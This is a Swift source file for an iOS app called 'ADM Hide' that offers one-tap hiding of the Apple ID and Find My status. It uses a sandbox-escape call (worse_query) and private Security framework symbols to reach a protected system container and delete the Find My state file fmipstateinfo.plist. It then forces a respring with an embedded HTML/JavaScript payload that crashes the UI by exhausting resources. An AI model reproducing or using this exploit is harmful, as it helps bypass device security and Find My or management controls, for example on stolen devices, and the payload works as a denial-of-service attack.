import SwiftUI
import WebKit
import Security
import Darwin

// 目标路径常量
let FMIP_DIR  = "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.icloud.findmydevice.managed/Library/Preference"
let FMIP_FILE = "fmipstateinfo.plist"
let APP_GROUP = "group.com.admhide.tool"
let FALLBACK_GROUP = "group.com.admhide.tool"

// 动态获取签名里实际授予的 App Group（签名服务可能改名, 用实际收到的组）
// iOS SDK 不公开 SecTask，走 dlopen/dlsym
func effectiveGroup() -> String? {
    guard let sec = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_LAZY) else { return nil }
    defer { dlclose(sec) }
    typealias CreateFn = @convention(c) (CFAllocator?) -> CFTypeRef?
    typealias CopyFn = @convention(c) (CFTypeRef?, CFString, UnsafeMutablePointer<Unmanaged<CFError>?>?) -> CFTypeRef?
    guard let createSym = dlsym(sec, "SecTaskCreateFromSelf"),
          let copySym = dlsym(sec, "SecTaskCopyValueForEntitlement") else { return nil }
    let create = unsafeBitCast(createSym, to: CreateFn.self)
    let copy = unsafeBitCast(copySym, to: CopyFn.self)
    guard let task = create(nil),
          let val = copy(task, "com.apple.security.application-groups" as CFString, nil) else { return nil }
    let groups = (val as? NSArray) as? [String] ?? []
    guard !groups.isEmpty else { return nil }
    // 优先使用包含原名的, 否则用第一个
    return groups.first(where: { $0.contains("admhide") }) ?? groups.first!
}

struct ContentView: View {
    @State var log: String = "就绪。\n"
    @State var busy = false

    var body: some View {
        VStack(spacing: 12) {
            Text("ADM Hide").font(.largeTitle).bold()
            Text("一键隐藏 ID / 关闭查找状态").font(.subheadline).foregroundColor(.gray)

            Button(action: { runHide() }) {
                Text("一键删除（隐藏）")
                    .font(.title2).bold()
                    .frame(maxWidth: .infinity)
                    .padding()
                    .background(Color.red)
                    .foregroundColor(.white)
                    .cornerRadius(12)
            }.disabled(busy)

            Button(action: { runCheck() }) {
                Text("检查沙盒")
                    .font(.headline)
                    .frame(maxWidth: .infinity)
                    .padding()
                    .background(Color.orange)
                    .foregroundColor(.white)
                    .cornerRadius(12)
            }.disabled(busy)

            Button(action: { runRestore() }) {
                Text("恢复备份")
                    .font(.headline)
                    .frame(maxWidth: .infinity)
                    .padding()
                    .background(Color.blue)
                    .foregroundColor(.white)
                    .cornerRadius(12)
            }.disabled(busy)

            ScrollView {
                Text(log)
                    .font(.system(.caption, design: .monospaced))
                    .frame(maxWidth: .infinity, alignment: .leading)
                    .padding()
            }
            .background(Color(.secondarySystemBackground))
            .cornerRadius(8)
        }
        .padding()
    }

    // 诊断：读自身签名中的 entitlements
    func runCheck() {
        busy = true
        log += ">>> 检查开始\n"
        // 1) 签名中的 App Group entitlement（iOS SDK 不公开 SecTask，走 dlsym）
        let sec = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_LAZY)
        if let secHandle = sec {
            typealias CreateFn = @convention(c) (CFAllocator?) -> CFTypeRef?
            typealias CopyFn = @convention(c) (CFTypeRef?, CFString, UnsafeMutablePointer<Unmanaged<CFError>?>?) -> CFTypeRef?
            if let createSym = dlsym(secHandle, "SecTaskCreateFromSelf") {
                let create = unsafeBitCast(createSym, to: CreateFn.self)
                if let task = create(nil) {
                    if let copySym = dlsym(secHandle, "SecTaskCopyValueForEntitlement") {
                        let copy = unsafeBitCast(copySym, to: CopyFn.self)
                        if let val = copy(task, "com.apple.security.application-groups" as CFString, nil) {
                            let groups = (val as? NSArray) as? [String] ?? []
                            log += "[OK] 签名里的 App Group: \(groups)\n"
                            log += "     使用 group: \(effectiveGroup() ?? "无")\n"
                            log += "     目标 group: \(APP_GROUP) \(groups.contains(APP_GROUP) ? "✅ 匹配" : "❌ 不匹配")\n"
                        } else {
                            log += "[失败] 签名中没有 App Group 权限!\n"
                            log += "     => 签名工具把它剥了, 必须换 AltStore/Impactor 用自己的 Apple ID 签\n"
                        }
                        if let teamVal = copy(task, "com.apple.developer.team-identifier" as CFString, nil) {
                            if let team = teamVal as? String {
                                log += "[信息] Team ID: \(team)\n"
                            }
                        }
                    }
                }
            } else {
                log += "[信息] 此系统无 SecTask 符号，跳过签名检查\n"
            }
            dlclose(secHandle)
        }
        // 2) 容器路径
        let fm = FileManager.default
        if let grpURL = fm.containerURL(forSecurityApplicationGroupIdentifier: effectiveGroup() ?? FALLBACK_GROUP) {
            log += "[OK] App Group 容器: \(grpURL.path)\n"
        } else {
            log += "[失败] containerURL 返回空 => iOS 没有为这个 group 创建容器\n"
        }
        // 3) 令牌获取测试
        let handle = worse_query(FMIP_DIR, effectiveGroup() ?? FALLBACK_GROUP, false, true)
        if handle < 0 {
            log += "[失败] worse_query 令牌: code \(handle)\n"
            if handle == -1 { log += "     => App Group 不可用 (签名问题)\n" }
            if handle == -2 { log += "     => 系统版本不支持\n" }
            if handle == -5 { log += "     => 查询被拒 (路径或组不被允许)\n" }
        } else {
            log += "[OK] worse_query 令牌获取成功 (handle \(handle))\n"
            worse_query_release(handle)
        }
        busy = false
    }

    // 备份文件到 app Documents
    func backupPath() -> URL {
        FileManager.default.urls(for: .documentDirectory, in: .userDomainMask)[0]
            .appendingPathComponent(FMIP_FILE + ".bak")
    }

    func runHide() {
        busy = true
        log += ">>> 开始：获取沙盒令牌...\n"
        let handle = worse_query(FMIP_DIR, effectiveGroup() ?? FALLBACK_GROUP, false, true)
        if handle < 0 {
            log += "[失败] 令牌获取失败 (code \(handle))\n"
            if handle == -1 { log += "     => 请先点\"检查沙盒\"确认签名问题\n" }
            busy = false
            return
        }
        log += "[OK] 令牌已获取\n"
        let fm = FileManager.default
        let src = URL(fileURLWithPath: FMIP_DIR).appendingPathComponent(FMIP_FILE)
        do {
            if fm.fileExists(atPath: src.path) {
                try? fm.removeItem(at: backupPath())
                try fm.copyItem(at: src, to: backupPath())
                log += "[OK] 已备份到 app 文档目录 (\(FMIP_FILE).bak)\n"
            } else {
                log += "[提示] 目标文件不存在，跳过备份\n"
            }
            if fm.fileExists(atPath: src.path) {
                try fm.removeItem(at: src)
                log += "[OK] 已删除 \(FMIP_FILE)\n"
            }
        } catch {
            log += "[失败] 文件操作错误: \(error.localizedDescription)\n"
        }
        worse_query_release(handle)
        log += ">>> 触发界面重启 (respring)...\n"
        respring()
        busy = false
    }

    func runRestore() {
        busy = true
        log += ">>> 开始恢复...\n"
        let handle = worse_query(FMIP_DIR, effectiveGroup() ?? FALLBACK_GROUP, false, true)
        if handle < 0 {
            log += "[失败] 令牌获取失败 (code \(handle))\n"
            busy = false
            return
        }
        let fm = FileManager.default
        let bak = backupPath()
        let dst = URL(fileURLWithPath: FMIP_DIR).appendingPathComponent(FMIP_FILE)
        do {
            if fm.fileExists(atPath: bak.path) {
                try? fm.removeItem(at: dst)
                try fm.copyItem(at: bak, to: dst)
                log += "[OK] 已从备份恢复\n"
            } else {
                log += "[失败] 没有找到备份文件\n"
            }
        } catch {
            log += "[失败] \(error.localizedDescription)\n"
        }
        worse_query_release(handle)
        busy = false
    }

    // respring：WebView 资源耗尽法（源自 Erosion 开源实现, GPL-3.0）
    func respring() {
        DispatchQueue.main.asyncAfter(deadline: .now() + 0.3) {
            let web = WKWebView(frame: .zero)
            if let win = UIApplication.shared.connectedScenes
                .compactMap({ $0 as? UIWindowScene }).first?.windows.first {
                win.addSubview(web)
            }
            let html = """
            <html><body><iframe id="f" srcdoc="" sandbox="allow-scripts"></iframe>
            <script>
            const f=document.getElementById('f');
            f.srcdoc=`<html><body><script>
            const c=document.createElement('div');
            c.style.cssText='perspective:1px;perspective-origin:9999999% 9999999%;';
            document.body.appendChild(c);
            for(let i=0;i<500;i++){let d=document.createElement('div');
            d.style.cssText='position:absolute;width:100vw;height:100vh;backdrop-filter:blur(100px);-webkit-backdrop-filter:blur(100px);transform:translate3d(100000px,100000px,'+i+'px) rotateY(90deg);';
            c.appendChild(d);}
            setInterval(()=>{navigator.share({title:'R',text:'R'.repeat(100000)}).catch(()=>{});
            let x=new Uint8Array(10485760);crypto.getRandomValues(x);},0);
            <\\/script></body></html>`;
            </script></body></html>
            """
            web.loadHTMLString(html, baseURL: nil)
        }
    }
}
